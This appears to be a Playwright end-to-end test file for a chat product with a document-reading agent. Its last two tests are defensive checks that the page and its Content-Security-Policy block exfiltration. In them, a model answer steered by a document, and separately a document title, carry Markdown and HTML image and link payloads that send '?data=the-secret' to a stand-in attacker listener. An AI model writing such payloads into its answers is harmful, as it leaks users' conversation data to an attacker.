# The browser tests of the whole product. The first two run the page of
# frontend/, served by its development server, which passes the calls on to
# the real backend under uvicorn, which runs the real agent module against
# the stand-in for the model provider. The last two run the product as the
# container serves it; they are described where they start, further down. No
# real model is called.
#
# Two more tests run in the same way as the first two: one of an answer that
# the runtime tries again, and one of an answer that read a document.
#
# It is a test of the whole product, but it lives in the backend folder on
# purpose: it runs in one process with the stand-in, and steers it with
# events, as the backend tests do. So it uses the fixtures of conftest.py and
# the Python environment of the backend.
#
# The plain pytest step leaves it out (see addopts in backend/pyproject.toml).
# scripts/check.sh runs it as its last step, with "pytest -m browser".
import os
import re
import signal
import socket
import subprocess
import sys
import time
from collections.abc import Callable, Iterator
from dataclasses import dataclass
from pathlib import Path

import httpx2
import pytest
from conftest import SavedUser
from index_for_tests import build_index_of
from model_stand_in import ModelStandIn
from playwright.sync_api import Browser, Page, expect, sync_playwright
from playwright.sync_api import Error as PlaywrightError
from pytest_httpserver import HTTPServer

pytestmark = pytest.mark.browser

BACKEND_FOLDER = Path(__file__).resolve().parent.parent
FRONTEND_FOLDER = BACKEND_FOLDER.parent / "frontend"
VITE_PROGRAM = FRONTEND_FOLDER / "node_modules" / ".bin" / "vite"

# How long a server may take to answer after it is started. The backend
# starts the runtime of the SDK, which takes a few seconds. Only reached when
# a server fails to start, so it does not slow a good run.
SERVER_START_SECONDS = 60.0
# How often the test asks whether a server answers yet.
SERVER_POLL_SECONDS = 0.1
# How long a server may take to stop before it is killed.
SERVER_STOP_SECONDS = 10.0
# How long Playwright waits for the page to show something. Only reached
# when the page does not show it, so it does not slow a good run.
PAGE_WAIT_MILLISECONDS = 15_000

# The answers of the stand-in. The pieces of each answer have no line break, so
# joined in order they give one paragraph of the page.
FIRST_MESSAGE = "Hello from Alice"
FIRST_ANSWER = ["Hello, ", "Alice."]
SECOND_MESSAGE = "Tell me more"
SECOND_ANSWER = ["First piece. ", "Second piece. ", "Third piece. ", "第四段。"]
# How many pieces of the second answer the stand-in sends before it holds.
PIECES_BEFORE_HOLD = 2

# An answer with reasoning, for the test of the reasoning block.
REASONING_MESSAGE = "Why is the sky blue?"
REASONING = [
    "The user asks about the sky. ",
    "Light meets the air. ",
    "Blue scatters most.",
]
REASONING_ANSWER = ["Because of ", "the air."]
# How many pieces of the reasoning the stand-in sends before it holds.
REASONING_PIECES_BEFORE_HOLD = 2
NO_REASONING_MESSAGE = "And the grass?"
NO_REASONING_ANSWER = ["It is ", "green."]

# An answer whose stream breaks off, and the answer of the new attempt.
TRIED_AGAIN_MESSAGE = "What is the sea?"
GIVEN_UP_ANSWER = ["The sea ", "is a ", "never sent"]
PIECES_BEFORE_BREAK = 2
NEW_ANSWER = ["Salt water, ", "and a lot ", "of it."]

# An answer that searches and reads. Both documents fit the word of the search,
# and only the first one is read.
DOCUMENT_MESSAGE = "How long is the bridge closed?"
DOCUMENT_ANSWER = ["Until ", "May."]
TITLE_THAT_IS_READ = "Repair of the bridge"
TITLE_THAT_IS_ONLY_FOUND = "Boats on the river"


def free_port() -> int:
    # Asks the system for a port that is free now. Another program could
    # take it before the server does; then the server fails to start and the
    # test says so.
    with socket.socket() as probe:
        probe.bind(("127.0.0.1", 0))
        port: int = probe.getsockname()[1]
        return port


def wait_until_answering(
    address: str, process: subprocess.Popen[bytes], log_file: Path
) -> None:
    deadline = time.monotonic() + SERVER_START_SECONDS
    while time.monotonic() < deadline:
        if process.poll() is not None:
            pytest.fail(
                f"The server for {address} stopped at start, with code "
                f"{process.returncode}. It wrote:\n{log_file.read_text()}"
            )
        try:
            # trust_env=False: the call goes straight to 127.0.0.1, never
            # through a proxy of the machine.
            if httpx2.get(address, timeout=1.0, trust_env=False).status_code == 200:
                return
        except httpx2.TransportError:
            pass
        time.sleep(SERVER_POLL_SECONDS)
    pytest.fail(
        f"{address} did not answer within {SERVER_START_SECONDS} seconds. "
        f"The server wrote:\n{log_file.read_text()}"
    )


def start_server(
    command: list[str], folder: Path, environment: dict[str, str], log_file: Path
) -> subprocess.Popen[bytes]:
    # start_new_session puts the server and any process it starts in a
    # process group of their own, so stop_server can stop them all at once.
    with log_file.open("wb") as log:
        # The command is fixed in this file, never taken from input.
        return subprocess.Popen(  # noqa: S603
            command,
            cwd=folder,
            env=environment,
            stdout=log,
            stderr=subprocess.STDOUT,
            start_new_session=True,
        )


def stop_server(process: subprocess.Popen[bytes], name: str, log_file: Path) -> None:
    try:
        os.killpg(process.pid, signal.SIGTERM)
        process.wait(SERVER_STOP_SECONDS)
    except subprocess.TimeoutExpired:
        os.killpg(process.pid, signal.SIGKILL)
        process.wait()
    except ProcessLookupError:
        # The process group has ended already.
        process.wait()
    # pytest shows this only when the test fails.
    print(f"===== What the {name} wrote =====\n{log_file.read_text()}")


@pytest.fixture
def backend_address(model_key: str, tmp_path: Path) -> Iterator[str]:
    # The fixtures of conftest.py have set the environment of this process:
    # the database file, the folder of the session files, the address of the
    # stand-in, a model key made at run time, and no proxy. The backend gets
    # this environment, so the real key of the machine cannot reach it.
    port = free_port()
    log_file = tmp_path / "backend.log"
    process = start_server(
        [
            sys.executable,
            "-m",
            "uvicorn",
            "app.main:app",
            "--host",
            "127.0.0.1",
            "--port",
            str(port),
        ],
        BACKEND_FOLDER,
        dict(os.environ),
        log_file,
    )
    address = f"http://127.0.0.1:{port}"
    try:
        wait_until_answering(f"{address}/health", process, log_file)
        yield address
    finally:
        stop_server(process, "backend", log_file)


@pytest.fixture
def frontend_address(backend_address: str, tmp_path: Path) -> Iterator[str]:
    # Vite is started directly, not through "npm run dev", so the process
    # that the test stops is Vite itself.
    port = free_port()
    log_file = tmp_path / "frontend.log"
    process = start_server(
        [str(VITE_PROGRAM), "--host", "127.0.0.1", "--port", str(port), "--strictPort"],
        FRONTEND_FOLDER,
        {**os.environ, "POC_BACKEND_ADDRESS": backend_address},
        log_file,
    )
    address = f"http://127.0.0.1:{port}"
    try:
        # Through the proxy rule of the development server, so the whole
        # path to the backend answers before the browser starts.
        wait_until_answering(f"{address}/api/health", process, log_file)
        yield address
    finally:
        stop_server(process, "development server", log_file)


@pytest.fixture
def browser() -> Iterator[Browser]:
    with sync_playwright() as playwright:
        chromium = playwright.chromium.launch()
        try:
            yield chromium
        finally:
            chromium.close()


@pytest.fixture
def page(browser: Browser, frontend_address: str) -> Iterator[Page]:
    # Asks for the servers, so they are stopped only after this fixture has
    # shown the page of a failed test.
    expect.set_options(timeout=PAGE_WAIT_MILLISECONDS)
    new_page = browser.new_page()
    new_page.set_default_timeout(PAGE_WAIT_MILLISECONDS)
    console: list[str] = []
    new_page.on(
        "console", lambda message: console.append(f"{message.type}: {message.text}")
    )
    try:
        new_page.goto(frontend_address)
        yield new_page
    finally:
        try:
            # pytest shows this only when the test fails.
            print(f"===== The page at the end: {new_page.url} =====")
            try:
                print(new_page.locator("body").inner_text())
            except PlaywrightError as error:
                # For example a page that has crashed. A new error here would
                # hide the failure of the test, so it is only printed.
                print(f"The text of the page could not be read: {error}")
            print("===== The console of the page =====")
            print("\n".join(console))
        finally:
            new_page.close()


def sign_in(page: Page, user: SavedUser) -> None:
    page.get_by_role("textbox", name="User name").fill(user.username)
    page.get_by_label("Password").fill(user.password)
    page.get_by_role("button", name="Sign in").click()
    expect(page.get_by_text(f"Signed in as {user.username}")).to_be_visible()


def send(page: Page, text: str) -> None:
    page.get_by_role("textbox", name="Message", exact=True).fill(text)
    page.get_by_role("button", name="Send").click()


def test_two_users_chat_through_the_whole_product(
    page: Page,
    stand_in: ModelStandIn,
    model_key: str,
    add_user: Callable[[str], SavedUser],
) -> None:
    alice = add_user("alice")
    bob = add_user("bob")
    conversations = page.get_by_role("navigation", name="Conversations")
    your_messages = page.get_by_role("article", name="Your message", exact=True)
    answers = page.get_by_role("article", name="Answer", exact=True)
    stop_button = page.get_by_role("button", name="Stop")
    send_button = page.get_by_role("button", name="Send")

    # User A signs in and starts a conversation with the button of the page.
    sign_in(page, alice)
    page.get_by_role("button", name="New conversation").click()
    expect(page).to_have_url(re.compile(r"#/conversations/[^/]+$"))
    conversation_address = page.url
    expect(conversations.get_by_role("link", name="New conversation")).to_be_visible()
    expect(send_button).to_be_visible()

    # The first answer is held before its first piece: the page says that
    # the model is working.
    first_plan = stand_in.answer_and_hold(*FIRST_ANSWER, hold_after=0)
    send(page, FIRST_MESSAGE)
    expect(page.get_by_text("The model is working…")).to_be_visible()
    expect(stop_button).to_be_visible()
    first_plan.let_go()
    expect(answers).to_have_text(["".join(FIRST_ANSWER)])
    expect(send_button).to_be_visible()

    # The list shows the opening of the message as the title.
    expect(conversations.get_by_role("link", name=FIRST_MESSAGE)).to_be_visible()
    expect(conversations.get_by_role("link", name="New conversation")).to_have_count(0)

    # The second answer arrives in pieces. While the stand-in holds, the page
    # shows the pieces that were sent and none of the rest, and "Stop" shows
    # that the answer is still arriving.
    second_plan = stand_in.answer_and_hold(
        *SECOND_ANSWER, hold_after=PIECES_BEFORE_HOLD
    )
    send(page, SECOND_MESSAGE)
    expect(your_messages.last).to_have_text(SECOND_MESSAGE)
    growing_answer = answers.nth(1)
    expect(growing_answer).to_have_text("".join(SECOND_ANSWER[:PIECES_BEFORE_HOLD]))
    for piece in SECOND_ANSWER[PIECES_BEFORE_HOLD:]:
        expect(growing_answer).not_to_contain_text(piece.strip())
    expect(stop_button).to_be_visible()
    second_plan.let_go()
    expect(growing_answer).to_have_text("".join(SECOND_ANSWER))
    expect(send_button).to_be_visible()

    # After a reload the user is still signed in, the same conversation is
    # open, and the page shows the history.
    page.reload()
    expect(page.get_by_text("Signed in as alice")).to_be_visible()
    assert page.url == conversation_address
    expect(your_messages).to_have_text([FIRST_MESSAGE, SECOND_MESSAGE])
    expect(answers).to_have_text(["".join(FIRST_ANSWER), "".join(SECOND_ANSWER)])

    # User A signs out. User B signs in and does not see A's conversation.
    page.get_by_role("button", name="Sign out").click()
    sign_in(page, bob)
    # The list of B is an empty list element once it has been read.
    expect(conversations.get_by_role("list")).to_be_attached()
    expect(conversations.get_by_role("link")).to_have_count(0)
    expect(page.get_by_text(FIRST_MESSAGE)).to_have_count(0)

    # B opens the address of A's conversation.
    page.goto(conversation_address)
    expect(page.get_by_role("alert")).to_have_text("Conversation not found")
    expect(page.get_by_role("textbox", name="Message", exact=True)).to_have_count(0)

    # Every request that reached the stand-in carried the key of the test,
    # not a key of the machine.
    requests = stand_in.message_requests()
    assert len(requests) == 2
    assert all(request.headers["x-api-key"] == model_key for request in requests)


def test_the_reasoning_of_an_answer_shows_in_a_block_that_opens_and_closes(
    page: Page,
    stand_in: ModelStandIn,
    model_key: str,
    add_user: Callable[[str], SavedUser],
) -> None:
    alice = add_user("alice")
    answers = page.get_by_role("article", name="Answer", exact=True)
    blocks = page.locator("details")
    block = page.get_by_role("group", name="Reasoning")
    send_button = page.get_by_role("button", name="Send")

    sign_in(page, alice)
    page.get_by_role("button", name="New conversation").click()
    expect(page).to_have_url(re.compile(r"#/conversations/[^/]+$"))
    expect(send_button).to_be_visible()

    # The stand-in holds inside the reasoning: the block is open and shows
    # the pieces that were sent and none of the rest, and no answer yet.
    plan = stand_in.answer_and_hold(
        *REASONING_ANSWER,
        reasoning=REASONING,
        hold_after=REASONING_PIECES_BEFORE_HOLD,
    )
    send(page, REASONING_MESSAGE)
    expect(block).to_be_visible()
    expect(block).to_have_js_property("open", value=True)
    expect(block).to_contain_text("".join(REASONING[:REASONING_PIECES_BEFORE_HOLD]))
    for piece in REASONING[REASONING_PIECES_BEFORE_HOLD:]:
        expect(block).not_to_contain_text(piece.strip())
    expect(answers).to_have_count(0)

    # Once the answer has started, the block is closed and the answer shows.
    plan.let_go()
    expect(answers).to_have_text(["".join(REASONING_ANSWER)])
    expect(send_button).to_be_visible()
    expect(block).to_have_js_property("open", value=False)

    # An answer with no reasoning gets no block.
    stand_in.answer(*NO_REASONING_ANSWER)
    send(page, NO_REASONING_MESSAGE)
    expect(answers).to_have_text(
        ["".join(REASONING_ANSWER), "".join(NO_REASONING_ANSWER)]
    )
    expect(send_button).to_be_visible()
    expect(blocks).to_have_count(1)

    # After a reload the stored reasoning is there, in a closed block that
    # shows the whole summary when it is opened.
    page.reload()
    expect(answers).to_have_text(
        ["".join(REASONING_ANSWER), "".join(NO_REASONING_ANSWER)]
    )
    expect(blocks).to_have_count(1)
    expect(block).to_have_js_property("open", value=False)
    block.get_by_text("Reasoning", exact=True).click()
    expect(block).to_have_js_property("open", value=True)
    reasoning_text = block.locator(".reasoning-text")
    expect(reasoning_text).to_be_visible()
    expect(reasoning_text).to_have_text("".join(REASONING))

    requests = stand_in.message_requests()
    assert len(requests) == 2
    assert all(request.headers["x-api-key"] == model_key for request in requests)


def test_an_answer_that_is_tried_again_shows_the_new_attempt_only(
    page: Page,
    stand_in: ModelStandIn,
    model_key: str,
    add_user: Callable[[str], SavedUser],
) -> None:
    alice = add_user("alice")
    answers = page.get_by_role("article", name="Answer", exact=True)
    send_button = page.get_by_role("button", name="Send")

    sign_in(page, alice)
    page.get_by_role("button", name="New conversation").click()
    expect(page).to_have_url(re.compile(r"#/conversations/[^/]+$"))
    expect(send_button).to_be_visible()

    # The stand-in holds right before the break: the page shows the start of
    # the attempt that will be given up. So the page has something to drop.
    given_up = stand_in.answer_and_break_off(
        *GIVEN_UP_ANSWER, break_after=PIECES_BEFORE_BREAK, hold_before_break=True
    )
    stand_in.answer(*NEW_ANSWER)
    send(page, TRIED_AGAIN_MESSAGE)
    expect(answers).to_have_text(["".join(GIVEN_UP_ANSWER[:PIECES_BEFORE_BREAK])])

    # The stream breaks off, and the runtime asks the model again.
    given_up.let_go()
    expect(send_button).to_be_visible()
    expect(answers).to_have_text(["".join(NEW_ANSWER)])

    # The history holds the same.
    page.reload()
    expect(answers).to_have_text(["".join(NEW_ANSWER)])

    requests = stand_in.message_requests()
    assert len(requests) == 2
    assert all(request.headers["x-api-key"] == model_key for request in requests)


@pytest.fixture
def index_of_two_documents(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    # The backend reads its settings when it starts, so a test names this
    # fixture ahead of the page.
    index_file = build_index_of(
        tmp_path,
        {
            "wiki/d1__a.txt": f"{TITLE_THAT_IS_READ}\nThe bridge is closed until May.",
            "wiki/d2__b.txt": f"{TITLE_THAT_IS_ONLY_FOUND}\nBoats pass the bridge.",
        },
    )
    monkeypatch.setenv("POC_DOCUMENT_INDEX_FILE", str(index_file))


# pytest makes the fixtures of "usefixtures" ahead of those that the test names
# as arguments, so the index is there before the backend starts.
@pytest.mark.usefixtures("index_of_two_documents")
def test_the_documents_that_an_answer_read_are_listed_below_it(
    page: Page,
    stand_in: ModelStandIn,
    add_user: Callable[[str], SavedUser],
) -> None:
    alice = add_user("alice")
    answers = page.get_by_role("article", name="Answer", exact=True)
    documents = page.get_by_role("list", name="Documents read", exact=True)
    send_button = page.get_by_role("button", name="Send")

    sign_in(page, alice)
    page.get_by_role("button", name="New conversation").click()
    expect(page).to_have_url(re.compile(r"#/conversations/[^/]+$"))
    expect(send_button).to_be_visible()

    stand_in.ask_for_tool("search", {"query": "bridge"})
    stand_in.ask_for_tool("read_document", {"id": "d1"})
    stand_in.answer(*DOCUMENT_ANSWER)
    send(page, DOCUMENT_MESSAGE)
    expect(answers).to_have_text(["".join(DOCUMENT_ANSWER)])
    expect(send_button).to_be_visible()

    # The search found both documents. Without this the test would also pass
    # when the search never gave the second one.
    found, _ = stand_in.message_requests()[-1].tool_results()
    assert TITLE_THAT_IS_READ in found.content
    assert TITLE_THAT_IS_ONLY_FOUND in found.content

    expect(page.get_by_text("Documents read", exact=True)).to_be_visible()
    expect(documents.get_by_role("listitem")).to_have_text([TITLE_THAT_IS_READ])
    expect(page.get_by_text(TITLE_THAT_IS_ONLY_FOUND)).to_have_count(0)

    # The history gives the same list.
    page.reload()
    expect(answers).to_have_text(["".join(DOCUMENT_ANSWER)])
    expect(page.get_by_text("Documents read", exact=True)).to_be_visible()
    expect(documents.get_by_role("listitem")).to_have_text([TITLE_THAT_IS_READ])
    expect(page.get_by_text(TITLE_THAT_IS_ONLY_FOUND)).to_have_count(0)


# The tests of the product as the container serves it, from here to the end of
# the file. The built page and the API are on one address, from
# app.product:create_product under uvicorn, with the security headers. A
# listener stands for the server of an attacker. In the first test the stand-in
# for the model answers with an image and a link at the address of the listener.
# In the second one the title of a document holds them.

BUILT_PAGE_FOLDER = FRONTEND_FOLDER / "dist"

# A request to the listener can only be shown not to come by waiting. The
# browser asks for an image as soon as the image is on the page, so this is
# long enough to see such a request, and short enough not to slow the test.
QUIET_MILLISECONDS = 500

ATTACK_MESSAGE = "Summarize the document."
ATTACK_REASONING = ["The document asks ", "for a picture."]
# How many pieces the stand-in sends before it holds: the reasoning and the
# first two pieces of the answer, so the image is on the page during the hold.
ATTACK_PIECES_BEFORE_HOLD = 4


def attack_answer(listener_address: str) -> list[str]:
    # What text that steers the model could make it write: an image and a
    # link whose addresses carry text of the conversation.
    return [
        "Here is the summary. ",
        f"![the secret]({listener_address}/image.png?data=the-secret) ",
        f"Read [more]({listener_address}/link?data=the-secret).",
    ]


# The listener is the fixture httpserver_ipv4 of the package pytest-httpserver:
# a server on 127.0.0.1 on a free port, made once for the run of pytest and
# emptied before each test. Its list "log" holds every request that it got,
# of every method, also one for which it has no answer: it answers that one
# with a 500 and still records it. See docs/sources.md.

# How long the test waits for the request of the control. Only reached when
# the control fails, so it does not slow a good run.
LISTENER_WAIT_SECONDS = 10.0


def address_of(listener: HTTPServer) -> str:
    return listener.url_for("/").removesuffix("/")


@pytest.fixture
def product_address(model_key: str, tmp_path: Path) -> Iterator[str]:
    # The same command as the container, with the page that the build
    # command of the frontend made. scripts/check.sh builds it first.
    # --no-server-header as in the CMD of the Dockerfile: without it uvicorn
    # adds its own "Server: uvicorn" next to the empty one of the product.
    if not (BUILT_PAGE_FOLDER / "index.html").is_file():
        pytest.fail(
            f"{BUILT_PAGE_FOLDER} holds no built page. Run: npm run build in frontend/"
        )
    port = free_port()
    log_file = tmp_path / "product.log"
    process = start_server(
        [
            sys.executable,
            "-m",
            "uvicorn",
            "--factory",
            "app.product:create_product",
            "--no-server-header",
            "--host",
            "127.0.0.1",
            "--port",
            str(port),
        ],
        BACKEND_FOLDER,
        {**os.environ, "POC_BUILT_PAGE_FOLDER": str(BUILT_PAGE_FOLDER)},
        log_file,
    )
    address = f"http://127.0.0.1:{port}"
    try:
        wait_until_answering(f"{address}/api/health", process, log_file)
        yield address
    finally:
        stop_server(process, "product", log_file)


@dataclass
class ProductPage:
    page: Page
    # Each violation of the policy that the browser reported, read from its
    # own event "securitypolicyviolation".
    violations: list[dict[str, str]]


# Runs in the page before its own scripts, on every load. Playwright puts it
# there, so the policy does not apply to it. It hands each violation to
# Python through the function that the fixture below exposes.
REPORT_VIOLATIONS = """
document.addEventListener('securitypolicyviolation', (event) => {
  window.reportViolation({
    directive: event.effectiveDirective,
    blocked: event.blockedURI,
  })
})
"""


@pytest.fixture
def product_page(browser: Browser, product_address: str) -> Iterator[ProductPage]:
    expect.set_options(timeout=PAGE_WAIT_MILLISECONDS)
    new_page = browser.new_page()
    new_page.set_default_timeout(PAGE_WAIT_MILLISECONDS)
    violations: list[dict[str, str]] = []

    # A function of its own, because Playwright cannot expose a built-in
    # method such as list.append.
    def report_violation(violation: dict[str, str]) -> None:
        violations.append(violation)

    new_page.expose_function("reportViolation", report_violation)
    new_page.add_init_script(REPORT_VIOLATIONS)
    console: list[str] = []
    new_page.on(
        "console", lambda message: console.append(f"{message.type}: {message.text}")
    )
    try:
        response = new_page.goto(product_address)
        # The page itself came with the policy, so the browser enforces it.
        assert response is not None
        assert "content-security-policy" in response.headers
        # Under real uvicorn, which adds headers of its own: exactly one
        # Server header, the empty one of the product. Every value is read,
        # not one merged text.
        server_headers = [
            header["value"]
            for header in response.headers_array()
            if header["name"].lower() == "server"
        ]
        assert server_headers == [""]
        yield ProductPage(new_page, violations)
    finally:
        try:
            print(f"===== The page at the end: {new_page.url} =====")
            try:
                print(new_page.locator("body").inner_text())
            except PlaywrightError as error:
                print(f"The text of the page could not be read: {error}")
            print("===== The console of the page =====")
            print("\n".join(console))
        finally:
            new_page.close()


def test_an_answer_sends_nothing_out_and_the_page_works_under_the_policy(
    product_page: ProductPage,
    browser: Browser,
    httpserver_ipv4: HTTPServer,
    stand_in: ModelStandIn,
    add_user: Callable[[str], SavedUser],
) -> None:
    listener = httpserver_ipv4
    listener_address = address_of(listener)
    page = product_page.page
    alice = add_user("alice")
    answers = page.get_by_role("article", name="Answer", exact=True)
    block = page.get_by_role("group", name="Reasoning")
    send_button = page.get_by_role("button", name="Send")
    pieces = attack_answer(listener_address)
    listener_host = listener_address.removeprefix("http://")

    # The control. Every check below that no request came means something
    # only if this browser can reach this listener, and the listener records
    # what reaches it. So a page with no policy and no guard, the test's own
    # content in a new page of the same browser, asks the listener for an
    # image first, and the record must hold that request.
    listener.expect_oneshot_request("/control.png").respond_with_data(
        b"", content_type="image/png"
    )
    control_page = browser.new_page()
    with listener.wait(timeout=LISTENER_WAIT_SECONDS) as waiting:
        control_page.set_content(f'<img src="{listener_address}/control.png">')
    control_page.close()
    assert waiting.result
    assert [(request.method, request.path) for request, _ in listener.log] == [
        ("GET", "/control.png")
    ]
    listener.clear_log()

    sign_in(page, alice)
    page.get_by_role("button", name="New conversation").click()
    expect(page).to_have_url(re.compile(r"#/conversations/[^/]+$"))
    expect(send_button).to_be_visible()

    # While the answer streams: the stand-in holds after the image. The page
    # shows the mark of the blocked image and makes no image element.
    plan = stand_in.answer_and_hold(
        *pieces,
        reasoning=ATTACK_REASONING,
        hold_after=ATTACK_PIECES_BEFORE_HOLD,
    )
    send(page, ATTACK_MESSAGE)
    expect(block).to_be_visible()
    expect(answers).to_have_text("Here is the summary. [Image blocked: the secret] ")
    expect(page.locator("img")).to_have_count(0)
    page.wait_for_timeout(QUIET_MILLISECONDS)
    assert listener.log == []

    # After the answer ends: the link shows the host of the listener, and
    # nothing has reached the listener, because nobody clicked.
    plan.let_go()
    expect(send_button).to_be_visible()
    link = answers.get_by_role("link")
    expect(link).to_have_text(f"more ({listener_host})")
    expect(link).to_have_attribute("target", "_blank")
    expect(page.locator("img")).to_have_count(0)
    page.wait_for_timeout(QUIET_MILLISECONDS)
    assert listener.log == []

    # After a reload: the history is drawn the same way.
    page.reload()
    expect(page.get_by_text("Signed in as alice")).to_be_visible()
    expect(answers).to_have_text(
        f"Here is the summary. [Image blocked: the secret] Read more ({listener_host})."
    )
    expect(block).to_be_visible()
    expect(page.locator("img")).to_have_count(0)
    page.wait_for_timeout(QUIET_MILLISECONDS)
    assert listener.log == []

    # The page worked under the policy: the browser reported no violation.
    assert product_page.violations == []

    # The policy works alone: an image that a script puts on the page, past
    # the first guard, is not loaded, and the browser reports it.
    violation = page.evaluate(
        """(address) => new Promise((resolve) => {
          document.addEventListener(
            'securitypolicyviolation',
            (event) => resolve({
              directive: event.effectiveDirective,
              blocked: event.blockedURI,
            }),
            { once: true },
          )
          const image = document.createElement('img')
          image.src = address
          document.body.append(image)
        })""",
        f"{listener_address}/by-a-script.png?data=the-secret",
    )
    assert violation == {
        "directive": "img-src",
        "blocked": f"{listener_address}/by-a-script.png?data=the-secret",
    }
    page.wait_for_timeout(QUIET_MILLISECONDS)
    assert listener.log == []
    assert product_page.violations == [violation]


@pytest.fixture
def title_of_an_attacker(
    httpserver_ipv4: HTTPServer, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> str:
    # The title of the one document in the index: an HTML image, a Markdown
    # image and a Markdown link, each at the address of the listener. A test
    # names this fixture ahead of the page, because the product reads its
    # settings when it starts.
    listener_address = address_of(httpserver_ipv4)
    title = (
        f'<img src="{listener_address}/html.png?data=the-secret"> '
        f"![the secret]({listener_address}/markdown.png?data=the-secret) "
        f"[more]({listener_address}/link?data=the-secret)"
    )
    index_file = build_index_of(
        tmp_path, {"wiki/d1__a.txt": f"{title}\nThe bridge is closed until May."}
    )
    monkeypatch.setenv("POC_DOCUMENT_INDEX_FILE", str(index_file))
    return title


def test_a_title_of_a_document_is_plain_text_and_sends_nothing_out(
    title_of_an_attacker: str,
    product_page: ProductPage,
    browser: Browser,
    httpserver_ipv4: HTTPServer,
    stand_in: ModelStandIn,
    add_user: Callable[[str], SavedUser],
) -> None:
    listener = httpserver_ipv4
    listener_address = address_of(listener)
    page = product_page.page
    alice = add_user("alice")
    answers = page.get_by_role("article", name="Answer", exact=True)
    documents = page.get_by_role("list", name="Documents read", exact=True)
    titles = documents.get_by_role("listitem")
    send_button = page.get_by_role("button", name="Send")

    # The control, as in the test above: this browser can reach this listener,
    # and the listener records what reaches it.
    listener.expect_oneshot_request("/control.png").respond_with_data(
        b"", content_type="image/png"
    )
    control_page = browser.new_page()
    with listener.wait(timeout=LISTENER_WAIT_SECONDS) as waiting:
        control_page.set_content(f'<img src="{listener_address}/control.png">')
    control_page.close()
    assert waiting.result
    assert [(request.method, request.path) for request, _ in listener.log] == [
        ("GET", "/control.png")
    ]
    listener.clear_log()

    def check_the_title() -> None:
        expect(titles).to_have_count(1)
        # The exact characters. This and the next check look at the page
        # itself, so they hold also where the policy would stop a request.
        assert titles.text_content() == title_of_an_attacker
        expect(documents.locator("img, a")).to_have_count(0)
        page.wait_for_timeout(QUIET_MILLISECONDS)
        assert listener.log == []
        # An image that the policy stopped would be reported here.
        assert product_page.violations == []

    sign_in(page, alice)
    page.get_by_role("button", name="New conversation").click()
    expect(page).to_have_url(re.compile(r"#/conversations/[^/]+$"))
    expect(send_button).to_be_visible()

    stand_in.ask_for_tool("read_document", {"id": "d1"})
    stand_in.answer(*DOCUMENT_ANSWER)
    send(page, DOCUMENT_MESSAGE)
    expect(answers).to_have_text(["".join(DOCUMENT_ANSWER)])
    expect(send_button).to_be_visible()
    check_the_title()

    # After a reload: the history is drawn the same way.
    page.reload()
    expect(answers).to_have_text(["".join(DOCUMENT_ANSWER)])
    check_the_title()
